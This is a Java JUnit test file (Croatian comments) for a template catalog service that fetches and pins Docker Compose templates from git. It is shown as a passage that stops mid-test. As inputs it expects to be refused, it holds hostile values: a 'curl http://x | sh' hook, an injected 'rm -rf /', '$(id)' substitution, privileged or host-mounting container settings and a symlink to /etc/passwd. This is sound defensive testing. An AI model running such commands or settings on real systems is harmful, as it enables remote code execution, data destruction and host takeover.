package net.slavus.spaas.templates;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.MessageDigest;
import java.util.ArrayList;
import java.util.HexFormat;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import net.slavus.spaas.auth.Audit;
import net.slavus.spaas.change.ConflictException;
import net.slavus.spaas.change.ValidationException;
import net.slavus.spaas.jobs.JobService;
import net.slavus.spaas.repo.ClusterConfig;
import net.slavus.spaas.repo.CommitInfo;
import net.slavus.spaas.repo.JGitStore;
import net.slavus.spaas.repo.RepoYaml;
import org.eclipse.jgit.api.Git;
import org.eclipse.jgit.lib.StoredConfig;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

/**
 * Katalog predložaka: izvor je lokalni git repo preko testne kuke ({@code file:} URL-ovi samo u testu), bez mreže.
 */
class CatalogServiceTest {

    static final String DEMO_TPL = """
            name: Demo
            description: Demo web servis
            expose:
              container: web
              port: 80
            backup:
              mode: online
            """;

    static String demoCompose(String tag) {
        return """
                services:
                  web:
                    image: nginx:%s
                    env_file: .env
                    restart: unless-stopped
                    networks: [internal, edge]
                    labels:
                      spaas.backup: none
                    deploy:
                      resources:
                        limits: {cpus: "0.5", memory: 128M}
                networks:
                  internal: {}
                  edge:
                    external: true
                """.formatted(tag);
    }

    @TempDir Path tmp;
    JGitStore git;
    CatalogRepo catalog;
    CatalogService service;
    TemplateStore store;
    final List<String> audit = new ArrayList<>();
    JobService jobs;

    @BeforeEach
    void setUp() throws Exception {
        jobs = new JobService(recordingAudit());
        Path bare = tmp.resolve("cluster.git");
        Git.init().setBare(true).setInitialBranch("main").setDirectory(bare.toFile()).call().close();
        git = new JGitStore(tmp.resolve("work"), bare.toUri().toString(), null);
        git.commit(Map.of("cluster.yml", utf8("name: t\nbaseDomain: example.com\nedgeNode: edge1\n")), Set.of(),
                "init", "test");
        git.push();
        catalog = new CatalogRepo(tmp.resolve("catalog"));
        service = new CatalogService(git, recordingAudit(), jobs,tmp.resolve("state"), CatalogService.Limits.DEFAULT,
                true);
        store = new TemplateStore(git);
    }

    @AfterEach
    void tearDown() {
        catalog.close();
    }

    private Audit recordingAudit() {
        return new Audit() {
            @Override
            public void record(String user, String action, String object) {
                audit.add(user + "|" + action + "|" + object);
            }
        };
    }

    static byte[] utf8(String s) {
        return s.getBytes(StandardCharsets.UTF_8);
    }

    static String sha256(String s) {
        try {
            return HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256").digest(utf8(s)));
        } catch (Exception e) {
            throw new IllegalStateException(e);
        }
    }

    /** Lokalni git repo kataloga (index.yml + templates/), commitovi i tagovi. */
    static final class CatalogRepo implements AutoCloseable {
        final Path dir;
        final Git g;
        final Map<String, String> entries = new LinkedHashMap<>();

        CatalogRepo(Path dir) throws Exception {
            this.dir = dir;
            g = Git.init().setInitialBranch("main").setDirectory(dir.toFile()).call();
            StoredConfig cfg = g.getRepository().getConfig();
            cfg.setBoolean("uploadpack", null, "allowReachableSHA1InWant", true);
            cfg.setBoolean("uploadpack", null, "allowAnySHA1InWant", true);
            cfg.save();
        }

        String url() {
            return dir.toUri().toString();
        }

        void write(String path, String content) throws IOException {
            Path p = dir.resolve(path);
            Files.createDirectories(p.getParent());
            Files.writeString(p, content);
        }

        /** Predložak i unos u indexu s ispravnim sha256 (osim ako {@code shaOverride} nije zadan). */
        void template(String id, String version, String status, String tpl, String compose, String shaOverride)
                throws IOException {
            write("templates/" + id + "/template.yml", tpl);
            write("templates/" + id + "/compose.yml", compose);
            entries.put(id, """
                      - id: %s
                        version: %s
                        status: %s
                        path: templates/%s
                        sha256:
                          template.yml: %s
                          compose.yml: %s
                    """.formatted(id, version, status, id, sha256(tpl),
                    shaOverride != null ? shaOverride : sha256(compose)));
        }

        void rawEntry(String id, String yaml) {
            entries.put(id, yaml);
        }

        void writeIndex(int formatVersion) throws IOException {
            write("index.yml", "name: test-katalog\nversion: " + formatVersion + "\nentries:\n"
                    + String.join("", entries.values()));
        }

        String commit(String tag) throws Exception {
            writeIndexIfMissing();
            g.add().addFilepattern(".").call();
            String id = g.commit().setMessage("katalog " + tag).setAuthor("t", "t@example.com")
                    .setCommitter("t", "t@example.com").setSign(false).call().getName();
            if (tag != null) {
                g.tag().setName(tag).setAnnotated(true).setMessage(tag).setSigned(false).call();
            }
            return id;
        }

        private void writeIndexIfMissing() throws IOException {
            if (!Files.exists(dir.resolve("index.yml"))) {
                writeIndex(1);
            }
        }

        @Override
        public void close() {
            g.close();
        }
    }

    private CatalogService.SourceView source(String name) {
        return service.list().stream().filter(s -> s.name().equals(name)).findFirst().orElseThrow();
    }

    private CatalogService.EntryView entry(String name, String id) {
        return source(name).entries().stream().filter(e -> e.id().equals(id)).findFirst().orElseThrow();
    }

    private String violationCode(ValidationException e) {
        return e.violations().getFirst().code();
    }

    /** Vendoranje iz kataloga glavni uz potvrdu commita kataloga koji je trenutno dohvaćen. */
    private String vendor(String id, boolean allowDraft, String head, String author) {
        return service.vendor("glavni", id, allowDraft, head, source("glavni").commit(), false, author);
    }

    /** Greška postoji i sadrži sve dijelove; poruka neuspjeha je sama greška (ili da je nema). */
    static void assertErrorContains(String error, String... parts) {
        assertNotNull(error, "očekivana greška s " + List.of(parts) + ", a greške nema");
        for (String part : parts) {
            assertTrue(error.contains(part), "greška ne sadrži „" + part + "“: " + error);
        }
    }

    private List<String> auditActions() {
        return audit.stream().map(a -> a.split("\\|")[1]).toList();
    }

    // --- sigurnost izvora ---

    @Test
    void onlyHttpsSources() throws Exception {
        for (String bad : List.of("http://example.com/katalog.git", "ssh://git@example.com/katalog.git",
                "git@example.com:org/katalog.git", "git://example.com/katalog.git", "file:///srv/katalog",
                "https://korisnik:lozinka@example.com/katalog.git", "https://token@example.com/katalog.git",
                "https://example.com/katalog.git?x=1", "https:///katalog.git", "HTTPS://example.com/a b",
                "https://example.com/katalog.git\nx", "")) {
            ValidationException e = assertThrows(ValidationException.class,
                    () -> CatalogSource.validate(new CatalogSource("glavni", bad, "v1"), false), bad);
            assertEquals("CATALOG_SOURCE_INVALID", violationCode(e), bad);
        }
        CatalogSource ok = CatalogSource.validate(
                new CatalogSource("glavni", " https://github.com/slavus/spaas-catalog.git ", "v1.0.0"), false);
        assertEquals("https://github.com/slavus/spaas-catalog.git", ok.url());

        // ref: tag ili puni commit, nikad grana ili kratki sha
        for (String badRef : List.of("refs/heads/main", "HEAD", "main~1", "abc123", "v1..2", "a/b", "", "-x",
                "v1.lock")) {
            ValidationException e = assertThrows(ValidationException.class,
                    () -> CatalogSource.validate(new CatalogSource("glavni", "https://example.com/k.git", badRef),
                            false), badRef);
            assertEquals("CATALOG_SOURCE_INVALID", violationCode(e), badRef);
        }
        assertEquals("0123456789abcdef0123456789abcdef01234567", CatalogSource.validate(new CatalogSource("glavni",
                "https://example.com/k.git", "0123456789abcdef0123456789abcdef01234567"), false).ref());
        assertThrows(ValidationException.class,
                () -> CatalogSource.validate(new CatalogSource("Ne Valja", "https://example.com/k.git", "v1"), false));

        // file: samo kroz testnu kuku; servis iz CDI-ja je nema
        CatalogService production = new CatalogService(git, recordingAudit(), jobs,tmp.resolve("prod"),
                CatalogService.Limits.DEFAULT, false);
        ValidationException file = assertThrows(ValidationException.class,
                () -> production.putSource(new CatalogSource("lokalni", catalog.url(), "v1"), "admin"));
        assertEquals("CATALOG_SOURCE_INVALID", violationCode(file));
        assertEquals(1, git.log(10, null).size(), "ništa nije commitano");

        // grana kao ref se odbija i pri dohvatu, iako izgleda kao ime taga
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "main"), "admin");
        CatalogService.SourceView v = service.refresh("glavni", "admin");
        assertNotNull(v.error());
        assertTrue(v.error().contains("grana"), v.error());
        assertNull(v.commit());
        assertTrue(v.entries().isEmpty());
        // izmjena izvora briše staru grešku dohvata
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        assertNull(source("glavni").error());

        // izvor u cluster.yml koji je netko ručno pokvario ne dohvaća se, nego se prikazuje greška
        git.commit(Map.of("cluster.yml", utf8("name: t\nbaseDomain: example.com\nedgeNode: edge1\ncatalogs:\n"
                + "  - {name: los, url: 'http://example.com/k.git', ref: v1}\n")), Set.of(), "ručno", "test");
        CatalogService.SourceView los = service.refresh("los", "admin");
        assertTrue(los.error().contains("https"), los.error());
    }

    @Test
    void sourcesAreCommittedWithAudit() throws Exception {
        String commit = service.putSource(new CatalogSource("glavni", "https://example.com/k.git", "v1"), "admin");
        CommitInfo last = git.log(1, null).getFirst();
        assertEquals(commit, last.id());
        assertTrue(last.message().startsWith("katalog: izvor glavni"), last.message());
        ClusterConfig c = RepoYaml.read(git.read("cluster.yml").orElseThrow(), ClusterConfig.class);
        assertEquals(List.of(new CatalogSource("glavni", "https://example.com/k.git", "v1", null, null)),
                c.catalogs());
        assertEquals("example.com", c.baseDomain(), "ostatak cluster.yml ostaje");

        service.putSource(new CatalogSource("glavni", "https://example.com/k.git", "v2"), "admin");
        assertEquals("v2", RepoYaml.read(git.read("cluster.yml").orElseThrow(), ClusterConfig.class).catalogs()
                .getFirst().ref());
        assertThrows(ValidationException.class,
                () -> service.putSource(new CatalogSource("drugi", "https://example.com/k.git", "v1"), "admin"),
                "isti URL dvaput");

        service.removeSource("glavni", "admin");
        assertTrue(RepoYaml.read(git.read("cluster.yml").orElseThrow(), ClusterConfig.class).catalogs().isEmpty());
        assertEquals(List.of(
                "admin|katalog izvor promijenjen|glavni https://example.com/k.git@v1",
                "admin|katalog izvor promijenjen|glavni https://example.com/k.git@v2",
                "admin|katalog izvor uklonjen|glavni"), audit);
        assertThrows(jakarta.ws.rs.NotFoundException.class, () -> service.removeSource("glavni", "admin"));
    }

    // --- index ---

    @Test
    void indexChecksumMismatchRejected() throws Exception {
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.template("krivi", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), "0".repeat(64));
        catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        CatalogService.SourceView v = service.refresh("glavni", "admin");
        assertNull(v.error(), v.error());

        CatalogService.EntryView bad = entry("glavni", "krivi");
        assertNotNull(bad.error());
        assertTrue(bad.error().contains("sha256") && bad.error().contains("compose.yml"), bad.error());
        assertNull(entry("glavni", "demo").error());

        String head = git.head();
        ValidationException e = assertThrows(ValidationException.class,
                () -> vendor("krivi", false, head, "admin"));
        assertEquals("CATALOG_ENTRY_INVALID", violationCode(e));
        assertEquals(head, git.head());

        // nepodržana verzija formata: cijeli katalog se odbija, prethodni ostaje
        catalog.writeIndex(2);
        catalog.commit("v2");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v2"), "admin");
        CatalogService.SourceView v2 = service.refresh("glavni", "admin");
        assertTrue(v2.error().contains("verzija formata"), v2.error());
    }

    @Test
    void invalidCatalogTemplateReportedNotSkipped() throws Exception {
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.template("nepoznat-kljuc", "1.0.0", "stable", DEMO_TPL + "root: true\n", demoCompose("1.27.0"),
                null);
        catalog.template("privilegiran", "1.0.0", "stable", DEMO_TPL,
                demoCompose("1.27.0").replace("restart: unless-stopped", "restart: unless-stopped\n    container_name: web"),
                null);
        catalog.rawEntry("izlaz", """
                  - id: izlaz
                    version: 1.0.0
                    status: stable
                    path: ../izvan
                    sha256: {template.yml: %s, compose.yml: %s}
                """.formatted("a".repeat(64), "b".repeat(64)));
        catalog.rawEntry("dodatno", """
                  - id: dodatno
                    version: 1.0.0
                    status: gotovo
                    path: templates/demo
                    skripta: install.sh
                    sha256: {template.yml: %s, compose.yml: %s}
                """.formatted("a".repeat(64), "b".repeat(64)));
        catalog.rawEntry("demo2", """
                  - id: demo
                    version: 1.0.1
                    status: stable
                    path: templates/demo
                    sha256: {template.yml: %s, compose.yml: %s}
                """.formatted(sha256(DEMO_TPL), sha256(demoCompose("1.27.0"))));
        catalog.writeIndex(1);
        catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        service.refresh("glavni", "admin");

        List<CatalogService.EntryView> entries = source("glavni").entries();
        assertEquals(List.of("demo", "nepoznat-kljuc", "privilegiran", "izlaz", "dodatno", "demo"),
                entries.stream().map(CatalogService.EntryView::id).toList(), "nijedan unos nije tiho preskočen");
        assertNull(entries.get(0).error());
        assertTrue(entries.get(1).error().contains("root"), entries.get(1).error());
        assertTrue(entries.get(2).error().contains("container_name"), entries.get(2).error());
        assertTrue(entries.get(3).error().contains("path"), entries.get(3).error());
        assertTrue(entries.get(4).error().contains("skripta"), entries.get(4).error());
        assertTrue(entries.get(5).error().contains("dvaput"), entries.get(5).error());
        for (String id : List.of("nepoznat-kljuc", "privilegiran")) {
            assertThrows(ValidationException.class, () -> vendor(id, false, git.head(), "admin"));
        }
    }

    /**
     * Lanac opskrbe: predložak iz kataloga ne dobiva pristup hostu, a backup hook (root na nodeu) smije samo
     * {@code docker compose exec -T} u kontejneru predloška; dopušten hook se vidi u diffu vendoranja.
     */
    @Test
    void catalogTemplatesWithHostAccessOrShellHooksAreRefused() throws Exception {
        String web = "restart: unless-stopped";
        Map<String, String> composes = new java.util.LinkedHashMap<>();
        composes.put("priv", demoCompose("1.27.0").replace(web, web + "\n    privileged: true"));
        composes.put("caps", demoCompose("1.27.0").replace(web, web + "\n    cap_add: [SYS_ADMIN]"));
        composes.put("hostnet", demoCompose("1.27.0").replace(web, web + "\n    network_mode: host"));
        composes.put("hostpid", demoCompose("1.27.0").replace(web, web + "\n    pid: host"));
        composes.put("dev", demoCompose("1.27.0").replace(web, web + "\n    devices: [\"/dev/sda:/dev/sda\"]"));
        composes.put("secopt", demoCompose("1.27.0").replace(web, web + "\n    security_opt: [\"seccomp:unconfined\"]"));
        composes.put("rootfs", demoCompose("1.27.0").replace("networks: [internal, edge]",
                "networks: [internal, edge]\n    volumes: [\"/:/host\"]"));
        for (var e : composes.entrySet()) {
            catalog.template(e.getKey(), "1.0.0", "stable", DEMO_TPL, e.getValue(), null);
        }
        Map<String, String> hooks = new java.util.LinkedHashMap<>();
        hooks.put("hook-sh", "curl http://x | sh");
        hooks.put("hook-semi", "docker compose exec -T web nginx -s reload; rm -rf /");
        hooks.put("hook-subst", "docker compose exec -T web echo $(id)");
        hooks.put("hook-other", "docker compose exec -T drugi ls");
        hooks.put("hook-flags", "docker compose -f /etc/x.yml exec -T web ls");
        for (var e : hooks.entrySet()) {
            catalog.template(e.getKey(), "1.0.0", "stable",
                    DEMO_TPL + "  pre:\n    - " + YAML_QUOTE(e.getValue()) + "\n", demoCompose("1.27.0"), null);
        }
        catalog.template("hook-ok", "1.0.0", "stable", DEMO_TPL.replace("mode: online", "mode: app-stop")
                + "  pre:\n    - docker compose exec -T -u nginx web nginx -s quit\n", demoCompose("1.27.0"), null);
        catalog.writeIndex(1);
        catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        service.refresh("glavni", "admin");

        for (String id : composes.keySet()) {
            String err = entry("glavni", id).error();
            assertNotNull(err, id);
            assertTrue(id.equals("rootfs") ? err.contains("_data") : err.contains("pristup hostu"), id + ": " + err);
            assertThrows(ValidationException.class, () -> vendor(id, false, git.head(), "admin"), id);
        }
        for (String id : hooks.keySet()) {
            String err = entry("glavni", id).error();
            assertNotNull(err, id);
            assertTrue(err.contains("root na nodeu"), id + ": " + err);
        }
        assertNull(entry("glavni", "hook-ok").error());
        CatalogService.Diff d = service.diff("glavni", "hook-ok");
        assertEquals(List.of("pre: docker compose exec -T -u nginx web nginx -s quit"), d.backupHooks());
    }

    private static String YAML_QUOTE(String s) {
        return "'" + s.replace("'", "''") + "'";
    }

    @Test
    void sizeLimitsAndSymlinksEnforced() throws Exception {
        CatalogService small = new CatalogService(git, recordingAudit(), jobs,tmp.resolve("state-small"),
                new CatalogService.Limits(1024 * 1024, 2048, 2), true);
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        String big = DEMO_TPL + "notes: " + "x".repeat(4000) + "\n";
        catalog.template("velik", "1.0.0", "stable", big, demoCompose("1.27.0"), null);
        catalog.commit("v1");
        small.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        small.refresh("glavni", "admin");
        CatalogService.EntryView velik = small.list().getFirst().entries().get(1);
        assertErrorContains(velik.error(), "prevelik");

        // previše unosa: cijeli index se odbija
        catalog.template("treci", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.writeIndex(1);
        catalog.commit("v2");
        small.putSource(new CatalogSource("glavni", catalog.url(), "v2"), "admin");
        assertErrorContains(small.refresh("glavni", "admin").error(), "unosa");

        // ukupna veličina repoa: granica je ispod i praznog repoa dohvata (konfiguracija i HEAD, oko 200 B), pa čuvar
        // prekida već pri prvoj provjeri, neovisno o veličini paketa (kompresija, verzija JGita)
        CatalogService tiny = new CatalogService(git, recordingAudit(), jobs,tmp.resolve("state-tiny"),
                new CatalogService.Limits(100, 2048, 10), true);
        tiny.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        assertErrorContains(tiny.refresh("glavni", "admin").error(), "prevelik");
        assertTrue(tiny.list().getFirst().entries().isEmpty(), tiny.list().getFirst().toString());

        // symlink umjesto datoteke predloška
        Files.delete(catalog.dir.resolve("templates/demo/compose.yml"));
        Files.createSymbolicLink(catalog.dir.resolve("templates/demo/compose.yml"), Path.of("/etc/passwd"));
        catalog.g.rm().addFilepattern("templates/demo/compose.yml").setCached(true).call();
        catalog.commit("v3");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v3"), "admin");
        service.refresh("glavni", "admin");
        assertErrorContains(entry("glavni", "demo").error(), "obična datoteka");
    }

    // --- vendoring ---

    @Test
    void vendoredTemplateIsCommittedAndPinned() throws Exception {
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        String catalogCommit = catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        CatalogService.SourceView v = service.refresh("glavni", "admin");
        assertEquals(catalogCommit, v.commit());
        assertTrue(Files.isDirectory(tmp.resolve("state").resolve("catalogs").resolve("glavni")));

        // katalog sam po sebi ne daje predložak: samo vendoriran u repo klastera
        assertThrows(jakarta.ws.rs.NotFoundException.class, () -> store.get("demo"));
        CatalogService.EntryView before = entry("glavni", "demo");
        assertNull(before.installedVersion());

        String commit = vendor("demo", false, git.head(), "admin");
        CommitInfo last = git.log(1, null).getFirst();
        assertEquals(commit, last.id());
        assertEquals("katalog glavni@v1: demo 1.0.0", last.message());
        assertEquals(DEMO_TPL, new String(git.read("templates/demo/template.yml").orElseThrow(), StandardCharsets.UTF_8));
        assertEquals(demoCompose("1.27.0"),
                new String(git.read("templates/demo/compose.yml").orElseThrow(), StandardCharsets.UTF_8));
        CatalogIndex.Pin pin = CatalogIndex.Pin.parse(git.read("templates/demo/.source.yml").orElseThrow());
        assertEquals("glavni", pin.catalog());
        assertEquals(catalog.url(), pin.url());
        assertEquals("v1", pin.ref());
        assertEquals(catalogCommit, pin.commit());
        assertEquals("1.0.0", pin.version());
        assertEquals("stable", pin.status());
        assertEquals(Map.of("template.yml", sha256(DEMO_TPL), "compose.yml", sha256(demoCompose("1.27.0"))),
                pin.sha256());
        assertTrue(audit.contains("admin|predložak iz kataloga|demo 1.0.0 (glavni@v1)"), audit.toString());

        CatalogService.EntryView after = entry("glavni", "demo");
        assertEquals("1.0.0", after.installedVersion());
        assertFalse(after.updateAvailable());
        assertFalse(after.modified());

        // servis ne ovisi o katalogu: bez izvora i bez lokalne kopije predložak je i dalje u repou
        service.removeSource("glavni", "admin");
        assertFalse(Files.exists(tmp.resolve("state").resolve("catalogs").resolve("glavni")));
        Template t = store.get("demo");
        assertEquals("Demo", t.name());
        TemplateStore.Info info = store.list().stream().filter(i -> i.id().equals("demo")).findFirst().orElseThrow();
        assertEquals("glavni", info.catalog());
        assertEquals("1.0.0", info.version());
        assertEquals("stable", info.status());
        assertNull(info.error());
    }

    @Test
    void commitRefFetchesExactCommitAndMovedTagIsReported() throws Exception {
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        String first = catalog.commit("v1");
        catalog.template("demo", "1.0.1", "stable", DEMO_TPL, demoCompose("1.27.1"), null);
        catalog.writeIndex(1);
        catalog.commit(null);

        service.putSource(new CatalogSource("glavni", catalog.url(), first), "admin");
        CatalogService.SourceView byCommit = service.refresh("glavni", "admin");
        assertEquals(first, byCommit.commit(), byCommit.error());
        assertEquals("1.0.0", entry("glavni", "demo").version());

        ClusterConfig c = RepoYaml.read(git.read("cluster.yml").orElseThrow(), ClusterConfig.class);
        assertEquals(first, c.catalogs().getFirst().commit(), "commit ref je ujedno i pin");

        // tag koji ne postoji
        service.putSource(new CatalogSource("glavni", catalog.url(), "v9"), "admin");
        assertErrorContains(service.refresh("glavni", "admin").error(), "v9");
    }

    /**
     * Sidro povjerenja je pinani commit: prvi uspješan dohvat taga zapisuje commit u cluster.yml (commit uz audit).
     * Tag koji se poslije pomakne je greška, sadržaj se ne zamjenjuje dok admin izričito ne prihvati novi commit.
     */
    @Test
    void movedTagIsAnErrorUntilRepinned() throws Exception {
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        String first = catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        assertNull(RepoYaml.read(git.read("cluster.yml").orElseThrow(), ClusterConfig.class).catalogs().getFirst()
                .commit(), "tag još nije pinan");

        CatalogService.SourceView v = service.refresh("glavni", "admin");
        assertNull(v.error(), v.error());
        assertEquals(first, v.commit());
        assertEquals(first, v.pinnedCommit());
        assertEquals(first, RepoYaml.read(git.read("cluster.yml").orElseThrow(), ClusterConfig.class).catalogs()
                .getFirst().commit());
        assertTrue(git.log(1, null).getFirst().message().startsWith("katalog: pin glavni"),
                git.log(1, null).getFirst().message());
        assertTrue(auditActions().contains("katalog pinan"), audit.toString());
        vendor("demo", false, git.head(), "admin");

        // netko je pomaknuo tag v1 na noviji commit
        catalog.template("demo", "1.0.1", "stable", DEMO_TPL, demoCompose("1.27.1"), null);
        catalog.writeIndex(1);
        String second = catalog.commit(null);
        catalog.g.tag().setName("v1").setAnnotated(true).setMessage("v1").setSigned(false).setForceUpdate(true).call();
        String head = git.head();
        CatalogService.SourceView moved = service.refresh("glavni", "admin");
        assertNotNull(moved.error());
        assertTrue(moved.error().contains("pomaknuo") && moved.error().contains("v1"), moved.error());
        assertEquals(second, moved.movedTo());
        assertEquals(first, moved.commit(), "sadržaj nije zamijenjen");
        assertEquals("1.0.0", entry("glavni", "demo").version());
        assertEquals(head, git.head(), "pin u cluster.yml se ne mijenja sam");

        // izričito ponovno pinanje (commit uz audit), zatim dohvat novog sadržaja
        service.repin("glavni", second, "admin");
        assertEquals(second, RepoYaml.read(git.read("cluster.yml").orElseThrow(), ClusterConfig.class).catalogs()
                .getFirst().commit());
        assertTrue(auditActions().contains("katalog ponovno pinan"), audit.toString());
        CatalogService.SourceView repinned = service.refresh("glavni", "admin");
        assertNull(repinned.error(), repinned.error());
        assertNull(repinned.movedTo());
        assertEquals(second, repinned.commit());
        CatalogService.EntryView demo = entry("glavni", "demo");
        assertEquals("1.0.1", demo.version());
        assertTrue(demo.commitMismatch(), "vendoran iz istog url/ref, ali drugog commita");
        assertTrue(demo.updateAvailable());

        assertThrows(ValidationException.class, () -> service.repin("glavni", "abc", "admin"));
    }

    /** Potvrda vendoranja vezana je i uz commit kataloga iz diffa, ne samo uz HEAD repoa klastera. */
    @Test
    void vendorConfirmationIsBoundToCatalogCommit() throws Exception {
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        String v1 = catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        CatalogService.SourceView first = service.refresh("glavni", "admin");
        assertNull(first.error(), first.error());
        CatalogService.Diff d = service.diff("glavni", "demo");
        assertEquals(v1, d.catalogCommit());
        assertEquals(Map.of("template.yml", sha256(DEMO_TPL), "compose.yml", sha256(demoCompose("1.27.0"))),
                d.sha256());

        catalog.template("demo", "1.0.1", "stable", DEMO_TPL, demoCompose("1.27.1"), null);
        catalog.writeIndex(1);
        String v2 = catalog.commit("v2");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v2"), "admin");
        // a failed refresh is only reported in the view; without this check it surfaces later as an unrelated
        // CATALOG_NOT_FETCHED ValidationException from vendor()
        CatalogService.SourceView second = service.refresh("glavni", "admin");
        assertNull(second.error(), second.error());
        assertEquals(v2, second.commit());

        String head = git.head();
        CatalogConflictException e = assertThrows(CatalogConflictException.class,
                () -> service.vendor("glavni", "demo", false, head, d.catalogCommit(), false, "admin"));
        assertEquals("CATALOG_CHANGED", e.code());
        assertThrows(CatalogConflictException.class,
                () -> service.vendor("glavni", "demo", false, head, null, false, "admin"));
        assertEquals(head, git.head());
        assertTrue(git.read("templates/demo/compose.yml").isEmpty());
    }

    @Test
    void crossCatalogReplaceMustBeExplicit() throws Exception {
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.commit("v1");
        try (CatalogRepo other = new CatalogRepo(tmp.resolve("drugi-katalog"))) {
            other.template("demo", "2.0.0", "stable", DEMO_TPL, demoCompose("1.28.0"), null);
            other.commit("v1");
            service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
            service.putSource(new CatalogSource("drugi", other.url(), "v1"), "admin");
            service.refresh("glavni", "admin");
            service.refresh("drugi", "admin");
            vendor("demo", false, git.head(), "admin");

            CatalogService.Diff d = service.diff("drugi", "demo");
            assertEquals("glavni", d.replacesCatalog());
            String head = git.head();
            ValidationException e = assertThrows(ValidationException.class,
                    () -> service.vendor("drugi", "demo", false, head, d.catalogCommit(), false, "admin"));
            assertEquals("CATALOG_OTHER_SOURCE", violationCode(e));
            assertEquals(head, git.head());
            service.vendor("drugi", "demo", false, head, d.catalogCommit(), true, "admin");
            assertEquals("drugi", CatalogIndex.Pin.parse(git.read("templates/demo/.source.yml").orElseThrow())
                    .catalog());
        }
    }

    // --- dohvat: granice, posao, zauzetost ---

    @Test
    void fetchGuardStopsSlowOrLargeDownloads() throws Exception {
        Path dir = Files.createDirectories(tmp.resolve("guard"));
        long[] now = {0};
        CatalogService.FetchGuard guard = new CatalogService.FetchGuard(dir, 1000, java.time.Duration.ofSeconds(120),
                () -> now[0]);
        assertFalse(guard.isCancelled());
        Files.write(dir.resolve("incoming.pack"), new byte[1500]);
        assertTrue(guard.isCancelled());
        assertTrue(guard.reason().contains("prevelik"), guard.reason());

        Path dir2 = Files.createDirectories(tmp.resolve("guard2"));
        CatalogService.FetchGuard slow = new CatalogService.FetchGuard(dir2, 1000, java.time.Duration.ofSeconds(120),
                () -> now[0]);
        now[0] = java.time.Duration.ofSeconds(121).toNanos();
        assertTrue(slow.isCancelled());
        assertTrue(slow.reason().contains("predugo"), slow.reason());

        // pravi dohvat: veliki nekompresibilni objekti prekidaju se tijekom prijenosa, ne tek nakon njega
        java.util.Random random = new java.util.Random(1);
        for (int i = 0; i < 6; i++) {
            byte[] b = new byte[100_000];
            random.nextBytes(b);
            Files.write(catalog.dir.resolve("blob" + i + ".bin"), b);
        }
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.commit("v1");
        CatalogService small = new CatalogService(git, recordingAudit(), jobs, tmp.resolve("state-guard"),
                new CatalogService.Limits(250_000, 256 * 1024, 10), true);
        small.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        assertErrorContains(small.refresh("glavni", "admin").error(), "prekinut", "prevelik");
        try (var s = Files.list(tmp.resolve("state-guard").resolve("catalogs"))) {
            assertEquals(List.of(), s.toList(), "privremeni direktorij je obrisan, katalog nije zamijenjen");
        }
    }

    @Test
    void refreshRunsAsJobAndBusyRefreshIsRejected() throws Exception {
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");

        String jobId = service.refreshJob("glavni", "admin");
        var job = jobs.get(jobId).orElseThrow();
        assertTrue(job.await(java.time.Duration.ofSeconds(30)));
        assertEquals("ok", job.status(), job.snapshot().log());
        assertNotNull(source("glavni").commit());

        // dok traje drugi dohvat, novi se odbija (409), a izvor se ne može ukloniti
        CatalogConflictException busy = service.whileFetching(() -> assertThrows(CatalogConflictException.class,
                () -> service.refreshJob(null, "admin")));
        assertEquals("CATALOG_BUSY", busy.code());
        CatalogConflictException removeBusy = service.whileFetching(() -> assertThrows(
                CatalogConflictException.class, () -> service.removeSource("glavni", "admin")));
        assertEquals("CATALOG_BUSY", removeBusy.code());

        // neuspio dohvat je neuspio posao s porukom izvora
        service.putSource(new CatalogSource("glavni", catalog.url(), "v9"), "admin");
        var failed = jobs.get(service.refreshJob("glavni", "admin")).orElseThrow();
